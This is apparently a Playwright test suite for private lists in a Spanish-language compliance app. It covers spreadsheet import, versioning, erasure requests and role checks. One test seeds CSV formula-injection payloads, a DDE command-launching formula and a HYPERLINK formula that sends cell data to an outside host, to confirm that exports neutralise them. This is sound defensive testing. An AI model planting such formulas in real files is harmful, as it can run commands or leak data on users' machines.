/** Private lists: bringing them from the spreadsheets people have, changing them, erasing someone and taking them away. */
import { expect, test, type Locator, type Page } from "@playwright/test";
import { sheet, workbook } from "../support/xlsx.js";
import { ask, bring, choose, createList, day, download, idOf, pathOf, person, press, said, section, send, title, unfold, unique, word } from "./reports.js";

test.describe.configure({ mode: "parallel", timeout: 120_000 });

const entries = (page: Page) => page.getByRole("table", { name: "Entradas de la lista" });
const cell = (page: Page, name: string) => entries(page).getByRole("row").filter({ hasText: name });

/** What each row of a table says, cell by cell. */
async function read(table: Locator): Promise<string[][]> {
  return table.locator("tbody tr").evaluateAll((rows) =>
    rows.map((row) => [...row.children].map((one) => (one as HTMLElement).innerText.replace(/\s+/g, " ").trim())),
  );
}

/** The big figures of the page, by what they count. */
async function figures(page: Page): Promise<Record<string, string>> {
  const all = await page.locator("main dl.figures > div").evaluateAll((parts) =>
    parts.map((part) => [part.querySelector("dt")!.innerText, part.querySelector("dd")!.innerText]),
  );
  return Object.fromEntries(all) as Record<string, string>;
}

type Card = { content_version: number; active_entries: number };
const card = (page: Page, list: string) => ask<Card>(page.request, `/v1/private-lists/${idOf(list)}`);

async function search(page: Page, words: string) {
  const asking = await page.locator("main").elementHandle();
  await page.getByLabel("Buscar en la lista").fill(words);
  await press(page, "Buscar");
  // The answer takes the place of the page that asked.
  await asking!.waitForElementState("hidden");
  await expect(page.getByLabel("Buscar en la lista")).toHaveValue(words);
}

test("an Excel file as people keep it becomes a list, and every row says what happened with it", async ({ page }) => {
  const list = await createList(page, unique("Proveedores excluidos"));
  const until = { date: "2027-12-31" };
  const file = workbook([
    { name: "Cálculos", hidden: true, rows: [["Nombre", "Categoría"], ["Una fila escondida", "Oculta"]] },
    {
      name: "Excluidos",
      merged: ["A1:H1", "A2:H2"],
      rows: [
        ["PROVEEDORES EXCLUIDOS"],
        ["Corte a diciembre de 2026"],
        [],
        [" NIT ", "RAZÓN SOCIAL", "Sigla", "Motivo", "Observaciones", "Soporte", "Vence", "Teléfono"],
        [999000101, "  Papeles  del Llano SAS ", "PDL", "Incumplimiento ", "No respondió por la garantía", "Acta 12", until, 6015550101],
        ["999.000.102-8", "Oficina Clara Ltda", null, "Incumplimiento", null, null, "31/12/2027"],
        [9990001035, "Suministros Andinos de Muestra SAS", null, "Conflicto", null, null, "indefinido"],
        [999000104, { formula: 'CONCATENATE("Construcciones"," Río Claro SAS")', value: "Construcciones Río Claro SAS" }, null, "Conflicto", null, null, "2027-06-30"],
        [999000101, "Papeles del Llano SAS", "PDL", "Incumplimiento", "No respondió por la garantía", "Acta 12", until],
        ["999000105-9", "Café Monte Verde SAS", null, "Conflicto"],
        [999000201, "Alcaldía de Ejemplo", null, "Conflicto", null, null, "31/02/2027"],
        [999000202, "Hospital San Ejemplo ESE", null, "Conflicto"],
        [999000202, "Hospital San Ejemplo ESE", null, "Multa"],
        [999000204, null, null, "Conflicto"],
        [null, "Total", null, null, "4 empresas"],
      ],
    },
    { name: "Instrucciones", rows: [["Llena una fila por empresa"]] },
  ]);
  await choose(page, list, "Terceros 2026.xlsx", file);

  const main = page.locator("main");
  await expect(main).toContainText("Se leyó la hoja Excluidos");
  await expect(main).toContainText("El archivo también tiene Instrucciones");
  await expect(main).toContainText("Los nombres de las columnas se tomaron de la fila 4");
  await expect(main).not.toContainText("Una fila escondida");
  await expect(page.getByLabel("Qué tiene la columna RAZÓN SOCIAL")).toHaveValue("primary_name");
  await expect(page.getByLabel("Qué tiene la columna Sigla")).toHaveValue("alias");
  await expect(page.getByLabel("Qué tiene la columna Teléfono")).toHaveValue("ignore");
  expect(await figures(page)).toEqual({ Entran: "4", Cambian: "0", "Quedan igual": "1", "Con problemas": "6" });
  const problems = await read(section(page, "Filas con problemas").getByRole("table"));
  expect(problems.map(([, row, problem]) => [row, problem])).toEqual([
    ["10", "El dígito de verificación no corresponde a ese NIT. Revisa los dos."],
    ["11", "La fecha de vigencia no se entiende. Escríbela como 31/12/2026."],
    ["12", "La misma empresa está en otra fila con datos distintos. Deja una sola. Está también en la fila 13"],
    ["13", "La misma empresa está en otra fila con datos distintos. Deja una sola. Está también en la fila 12"],
    ["14", "Falta el nombre."],
    ["15", "Falta la categoría."],
  ]);
  expect((await card(page, list)).content_version, "looking at a file saves nothing").toBe(0);

  // Leaving rows out is something a person says, not something that happens to them.
  const leave = page.getByLabel("Dejar por fuera 6 filas con problemas");
  await press(page, "Importar 4 entradas");
  await expect(leave).toBeFocused();
  await expect(page.getByRole("alert")).toHaveText("Marca esta casilla para continuar.");
  expect((await card(page, list)).content_version).toBe(0);
  await leave.check();
  await press(page, "Importar 4 entradas");
  await said(page, "La lista queda con 4 entradas");
  expect(await read(entries(page))).toEqual([
    ["Construcciones Río Claro SAS", "999.000.104-2", "Conflicto", "30 jun 2027"],
    ["Oficina Clara Ltda", "999.000.102-8", "Incumplimiento", "31 dic 2027"],
    ["Papeles del Llano SAS También PDL", "999.000.101-0", "Incumplimiento", "31 dic 2027"],
    ["Suministros Andinos de Muestra SAS", "999.000.103-5", "Conflicto", "Sin fecha"],
  ]);
  await page.getByRole("link", { name: "Papeles del Llano SAS" }).click();
  await expect(main).toContainText("No respondió por la garantía");
  await expect(main).toContainText("Acta 12");
  await expect(main).toContainText("El dígito de verificación lo calculó Traza");

  // The version says what was left out by its row, without repeating what the file said.
  await page.goto(`${list}/versiones/1`);
  await unfold(page, "Filas que no entraron y por qué");
  await expect(section(page, "El archivo")).toContainText("La fecha de vigencia no se entiende");
  await expect(section(page, "El archivo")).not.toContainText("Alcaldía de Ejemplo");

  await choose(page, list, "Terceros 2026.xlsx", file);
  expect(await figures(page)).toMatchObject({ Entran: "0", "Quedan igual": "5" });
  await expect(page.getByText("No hay nada que importar")).toBeVisible();
  await expect(page.getByRole("button", { name: /^Importar / })).toHaveCount(0);
});

test("a CSV keeps its accents, however Excel saved it", async ({ page }) => {
  const list = await createList(page, unique("Lista de un CSV"));
  const text = "sep=;\r\nIdentificación;Nombre;Categoría;Vigencia\r\n999000104;Construcciones Río Claro SAS;Señalada;1/9/2027\r\n";
  await choose(page, list, "windows.csv", Buffer.from(text, "latin1"));
  await press(page, "Importar 1 entrada");
  await said(page, "La lista queda con 1 entrada");
  expect(await read(entries(page))).toEqual([["Construcciones Río Claro SAS", "999.000.104-2", "Señalada", "1 sep 2027"]]);
  // «Texto Unicode» is another thing that Excel saves, with tabs.
  const tabs = text.slice(text.indexOf("\n") + 1).replaceAll(";", "\t");
  await choose(page, list, "unicode.txt", Buffer.from(`\ufeff${tabs}`, "utf16le"));
  await expect(page.getByText("No hay nada que importar")).toBeVisible();
});

test("a file that is not what its name says explains what to do", async ({ page }) => {
  const list = await createList(page, unique("Lista sin archivo"));
  const refused = async (name: string, bytes: Buffer, why: string) => {
    await page.goto(`${list}/importar`);
    await page.getByLabel("Archivo de Excel o CSV").setInputFiles({ name, mimeType: "application/octet-stream", buffer: bytes });
    await press(page, "Revisar el archivo");
    await expect(page.getByRole("alert").first()).toContainText(why);
  };
  await refused("reporte.xls", Buffer.from("<html><table><tr><td>Nombre</td></tr></table></html>"), "no es un libro de Excel, es una página web");
  await refused("vacio.csv", Buffer.from("\r\n;;\r\n"), "no tiene filas con datos");
  await refused("largo.csv", Buffer.from(`Nombre;Categoría\r\n${"Una empresa;Una\r\n".repeat(5_001)}`), "más de 5.000 filas");
  expect((await card(page, list)).content_version).toBe(0);
});

test("replacing a list takes out who is not in the file, and each version says what changed", async ({ page }) => {
  const list = await createList(page, unique("Lista que se reemplaza"));
  const names = ["NIT", "Nombre", "Categoría"];
  await bring(page, list, [names, [999000101, "Papeles del Llano SAS", "Multa"], [999000102, "Oficina Clara Ltda", "Multa"], [999000103, "Suministros Andinos", "Multa"]]);
  const file = Buffer.from(`${names.join(";")}\n999000102;Oficina Clara Ltda;Conflicto\n999000103;Suministros Andinos;Multa\n999000104;Construcciones Río Claro SAS;Multa\n`);
  await choose(page, list, "nueva.csv", file);
  await page.getByRole("radio", { name: "Reemplazar toda la lista" }).check();
  await press(page, "Actualizar la vista previa");
  await expect.poll(() => figures(page)).toEqual({ Entran: "1", Cambian: "1", "Quedan igual": "1", "Con problemas": "0", Salen: "1" });
  await expect(await unfold(page, "1 entrada que sale")).toContainText("Papeles del Llano SAS");
  await expect(await unfold(page, "1 entrada que cambia")).toContainText("Categoría");
  await press(page, "Importar 3 cambios");
  await said(page, "La lista queda con 3 entradas");
  await expect(entries(page)).not.toContainText("Papeles del Llano SAS");

  await page.getByRole("link", { name: "Versiones", exact: true }).click();
  await expect(page.getByRole("listitem").filter({ hasText: "Versión 2" })).toContainText("1 entró, 1 cambió, 1 salió");
  await page.getByRole("link", { name: "Versión 2", exact: true }).click();
  const changes = (await read(page.getByRole("table", { name: "Entradas que cambiaron en esta versión" }))).sort();
  expect(changes).toEqual([
    ["Construcciones Río Claro SAS", "Entró", "Multa"],
    ["Oficina Clara Ltda", "Cambió", "Conflicto"],
    ["Papeles del Llano SAS", "Salió", "Multa"],
  ]);
  // What a case was compared with can always be read again.
  await page.goto(`${list}?version=1`);
  await expect(page.locator("main")).toContainText("Estás viendo la versión 1");
  await expect(cell(page, "Oficina Clara Ltda")).toContainText("Multa");
  await expect(cell(page, "Papeles del Llano SAS")).toBeVisible();
});

test("nothing in a downloaded list runs as a formula, and the file comes back as it went", async ({ page }) => {
  const list = await createList(page, unique("Lista con signos"));
  const link = '=HYPERLINK("https://example.org/?x="&A1;"Ver")';
  await bring(page, list, [
    ["NIT", "Nombre", "Otros nombres", "Categoría", "Nota", "Referencia"],
    [999000101, "Papeles del Llano SAS", "@Papeles|-PDL", "+57 601 555", link, "=1+1"],
    [null, "=cmd|' /C calc'!A0", "", "Conflicto", "'Entre comillas", "-2+3"],
  ]);
  const more = await unfold(page, "Descargar la lista");
  const csv = await download(page, more.getByRole("button", { name: "Descargar en CSV" }));
  const excel = await download(page, more.getByRole("button", { name: "Descargar en Excel" }));
  expect(csv.name).toMatch(/\.csv$/);
  expect(excel.name).toMatch(/\.xlsx$/);
  const text = csv.bytes.toString("utf8");
  expect(text.startsWith("\ufeff"), "Excel needs this mark to read the accents").toBe(true);
  const cells = [...text.slice(1).matchAll(/"((?:[^"]|"")*)"|([^,\r\n"]+)/g)].map(([, quoted, plain]) => quoted ?? plain!);
  expect(cells.filter((one) => /^[=+\-@\t\r]/.test(one))).toEqual([]);
  expect(cells.some((one) => one.startsWith("'=HYPERLINK"))).toBe(true);
  // Every cell of the workbook is text, so a sign at the beginning does nothing there.
  expect(sheet(excel.bytes).flat()).toEqual(expect.arrayContaining([link, "=1+1", "@Papeles | -PDL", "=cmd|' /C calc'!A0"]));

  const copy = await createList(page, unique("Copia de la lista con signos"));
  await choose(page, copy, excel.name, excel.bytes);
  await press(page, "Importar 2 entradas");
  await said(page, "La lista queda con 2 entradas");
  await choose(page, copy, csv.name, csv.bytes);
  await expect(page.getByText("No hay nada que importar")).toBeVisible();
});

test("someone in the list is found by any of their names or digits, and the search stays out of the address", async ({ page }) => {
  const list = await createList(page, unique("Lista para buscar"));
  await bring(page, list, [
    ["NIT", "Nombre", "Sigla", "Categoría"],
    [999000101, "Papeles del Llano SAS", "PDL", "Multa"],
    [999000104, "Construcciones Río Claro S.A.S.", null, "Multa"],
    [999000105, "Café Monte Verde SAS", null, "Multa"],
    [null, "José Ñáñez Ejemplo", null, "Conflicto"],
  ]);
  for (const [words, found] of [
    ["llano PAPELES", "Papeles del Llano SAS"],
    ["pdl", "Papeles del Llano SAS"],
    ["999.000.105", "Café Monte Verde SAS"],
    ["cafe verde", "Café Monte Verde SAS"],
    ["jose nanez", "José Ñáñez Ejemplo"],
    ["Río Claro SAS", "Construcciones Río Claro S.A.S."],
  ] as const) {
    await search(page, words);
    await expect(entries(page).getByRole("link")).toHaveText([found]);
    expect(new URL(page.url()).search, "what people look for is not in the address").toBe("");
  }
  await search(page, "nadie con este nombre");
  await expect(page.getByRole("heading", { name: "Nadie coincide con esa búsqueda" })).toBeVisible();
  await page.getByRole("link", { name: "Quitar la búsqueda" }).click();
  await expect(entries(page).getByRole("link")).toHaveCount(4);
});

test("an entry is written by hand, corrected, taken off the list and brought back", async ({ page }) => {
  const list = await createList(page, unique("Lista a mano"));
  await page.getByRole("link", { name: "Agregar una entrada" }).click();
  await page.getByLabel("Nombre o razón social").fill("Oficina Clara Ltda");
  await page.getByLabel("NIT").fill("999000102-3");
  await page.getByLabel("Categoría").fill("Conflicto");
  await press(page, "Agregar a la lista");
  await expect(page.getByRole("alert").first()).toContainText("El dígito de verificación no corresponde");
  await page.getByLabel("NIT").fill("999000102-8");
  await page.getByLabel("Nota privada").fill("Es de la prima del gerente.");
  await press(page, "Agregar a la lista");
  await said(page, "Entrada agregada");

  await page.getByRole("link", { name: "Oficina Clara Ltda" }).click();
  const correct = await unfold(page, "Corregir la entrada");
  await correct.getByLabel("Categoría").fill("Conflicto declarado");
  await correct.getByLabel("Por qué cambia").fill("La declaración ya está firmada.");
  await press(correct, "Guardar los cambios");
  await said(page, "Entrada guardada");
  await expect(section(page, "Cambios").getByRole("listitem")).toHaveCount(2);

  const goodbye = await unfold(page, "Quitarla de la lista");
  await goodbye.getByLabel("Por qué sale").fill("Terminó el conflicto.");
  const entry = pathOf(page);
  await press(goodbye, "Quitar de la lista");
  await said(page, "La entrada salió de la lista");
  await expect(page.getByRole("heading", { name: "Esta versión no tiene entradas" })).toBeVisible();
  await page.goto(entry);
  await expect(page.locator("main")).toContainText("Salió en la versión 3. Terminó el conflicto.");
  const back = await unfold(page, "Volver a agregarla");
  await expect(back.getByLabel("Nota privada")).toHaveValue("Es de la prima del gerente.");
  await press(back, "Agregar a la lista");
  await said(page, "Entrada guardada");
  await page.goto(list);
  await expect(cell(page, "Oficina Clara Ltda")).toContainText("Conflicto declarado");
});

test("someone asks to be erased: no version remembers them and no file brings them back", async ({ page }) => {
  const list = await createList(page, unique("Lista con una solicitud"));
  const rows = [
    ["NIT", "Nombre", "Sigla", "Categoría", "Nota"],
    [999000105, "Café Monte Verde SAS", "Verdemonte", "Multa", "Dato que pidieron borrar"],
    [999000104, "Construcciones Río Claro SAS", null, "Multa", null],
  ];
  await bring(page, list, rows);
  await bring(page, list, [["NIT", "Nombre", "Categoría"], [999000103, "Suministros Andinos", "Multa"]]);
  await page.getByRole("link", { name: "Café Monte Verde SAS" }).click();
  const entry = pathOf(page);
  await (await unfold(page, "Borrarla de todas las versiones")).getByRole("link", { name: "Ver qué se borraría" }).click();
  await expect(title(page)).toHaveText("Borrar a Café Monte Verde SAS de todas las versiones");
  await expect(section(page, "Qué se borra")).toContainText("en las versiones 1 a 2");
  await expect(section(page, "Qué se borra")).toContainText("La lista queda en la versión 3");
  await page.getByLabel("Número de la solicitud").fill("PQR 1024");
  await page.getByLabel(/^Entiendo qué se borra/).check();
  await press(page, "Borrar de todas las versiones");
  await said(page, "Entrada borrada");
  await expect(title(page)).toHaveText("Comprobante de la solicitud");
  await expect(page.locator("main")).toContainText("PQR 1024");

  const texts = ["Café Monte Verde", "Verdemonte", "999000105", "Dato que pidieron borrar"];
  const id = idOf(list);
  for (const address of [`${entry}/comprobante`, list, `${list}?version=1`, `${list}/versiones`, `${list}/versiones/1`, `${list}/datos`]) {
    await page.goto(address);
    for (const text of texts) await expect(page.locator("main"), address).not.toContainText(text);
  }
  const answers = [
    await send(page.request, `/v1/private-lists/${id}/entries/search`, { version: 1, limit: 50 }),
    await send(page.request, `/v1/private-lists/${id}/exports`, { version: 1 }),
    await ask(page.request, `/v1/private-lists/${id}/versions?limit=20`),
  ];
  for (const text of texts) expect(JSON.stringify(answers)).not.toContain(text);
  const history = await page.request.get(`/v1/private-lists/${id}/entries/${idOf(entry)}/history`);
  expect(history.status()).toBe(403);
  expect(await history.text()).toContain("Esta entrada se borró de todas las versiones");
  // Whoever kept its address reads what happened with it.
  await page.goto(entry);
  await expect(title(page)).toHaveText("Esta entrada ya no se puede leer");
  await expect(page.getByRole("link", { name: "Ver el comprobante" })).toHaveAttribute("href", `${entry}/comprobante`);
  await page.goto(`${list}?version=1`);
  await search(page, "verdemonte");
  await expect(page.getByRole("heading", { name: "Nadie coincide con esa búsqueda" })).toBeVisible();

  await choose(page, list, "la misma.csv", Buffer.from(rows.map((row) => row.join(";")).join("\n")));
  expect(await figures(page)).toMatchObject({ Entran: "0", "Quedan igual": "1", "Con problemas": "1" });
  await expect(section(page, "Filas con problemas")).toContainText("Esta entrada se borró a petición de su titular y no vuelve con un archivo.");
});

test("a list is reviewed on time, changes hands and is retired for good", async ({ page }) => {
  const list = await createList(page, unique("Lista con responsable"), "Conflictos de interés declarados");
  await page.getByRole("link", { name: "Datos y plazo" }).click();
  const form = await unfold(page, "Cambiar estos datos");
  await form.getByLabel("Quién responde por ella").selectOption({ label: "Marta Ríos" });
  await form.getByLabel("Cada cuánto se revisa").selectOption({ label: "Cada mes" });
  await form.getByLabel("Hasta cuándo se conserva").fill(day(800));
  await form.getByLabel("Por qué cambian").fill("Marta recibió el área.");
  await press(form, "Guardar los datos");
  await said(page, "Datos guardados");
  await expect(section(page, "La lista")).toContainText("Marta Ríos");
  await page.getByLabel("Qué revisaste").fill("Todas las entradas con el área jurídica.");
  await press(page, "Confirmar que está al día");
  await said(page, "Revisión confirmada, la próxima es el");
  await press(page, "Retirar la lista");
  const dialog = page.getByRole("dialog");
  await dialog.getByLabel("Por qué se retira").fill("Pasó al sistema de cumplimiento.");
  await press(dialog, "Retirar la lista");
  await said(page, "Lista retirada");
  await expect(page.locator("main")).toContainText("La lista está retirada");
  // Its content stays until the day somebody chose, and nobody can bring that day forward.
  await expect(section(page, "Borrar su contenido")).toContainText("Se puede borrar después del");
  await page.goto(`${list}/borrar`);
  await expect(page.locator("main")).toContainText("Todavía no se puede borrar");
  await expect(page.getByRole("button", { name: "Borrar el contenido" })).toHaveCount(0);
  await page.goto(`${list}/importar`);
  await expect(page.locator("main")).toContainText("La lista está retirada");
});

test("the search box of every page finds a list by its name and never by who is in it", async ({ page, browser }) => {
  const [name, inside] = [unique("Proveedores que no cumplieron"), word("Empresa")];
  const list = await createList(page, name);
  await bring(page, list, [["Nombre", "Categoría"], [inside, "Conflicto"]]);
  const offered = async (who: Page, words: string) => {
    const answer = who.waitForResponse((reply) => new URL(reply.url()).searchParams.get("q") === words);
    await who.getByRole("combobox", { name: "Buscar en Traza" }).fill(words);
    return (await answer).text();
  };
  await page.goto("/cases");
  expect(await offered(page, inside)).not.toContain(list);
  expect(await offered(page, name)).toContain(list);
  await page.getByRole("option").filter({ hasText: name }).click();
  await expect(title(page)).toHaveText(name);
  const analyst = await person(browser, "usr_ana");
  if (analyst) expect(await offered(analyst, name), "an analyst only uses lists inside a case").not.toContain(list);
});

test("only who should opens a list", async ({ page, browser }) => {
  const name = unique("Lista reservada");
  const list = await createList(page, name);
  await bring(page, list, [["Nombre", "Categoría"], ["Empresa que nadie más debe ver", "Conflicto"]]);
  const analyst = await person(browser, "usr_ana");
  test.skip(!analyst, "this server has nobody with another role");
  await analyst!.goto("/lists");
  await expect(analyst!.getByRole("heading", { name: "Tu rol no abre las listas" })).toBeVisible();
  const reviewer = await person(browser, "usr_ramiro");
  await reviewer!.goto(list);
  await expect(cell(reviewer!, "Empresa que nadie más debe ver")).toBeVisible();
  await expect(reviewer!.getByText("Descargar la lista")).toHaveCount(0);
  await expect(reviewer!.getByRole("link", { name: "Importar un archivo" })).toHaveCount(0);
  const reader = await person(browser, "usr_vera");
  const api = `/v1/private-lists/${idOf(list)}`;
  for (const [who, addresses] of [
    [analyst!, [list, `${list}/versiones`, `${list}/datos`, api, `${api}/versions?limit=20`]],
    [reader!, ["/lists", list, "/v1/private-lists?limit=20"]],
    [reviewer!, [`${list}/importar`, `${list}/entradas/nueva`]],
  ] as const) {
    for (const address of addresses) {
      const reply = await who.request.get(address);
      expect(reply.status(), address).toBe(403);
      expect(await reply.text(), address).not.toContain(name);
    }
  }
  await send(analyst!.request, `${api}/entries/search`, { query: "Empresa" }, 403);
  await send(reviewer!.request, `${api}/exports`, {}, 403);
});
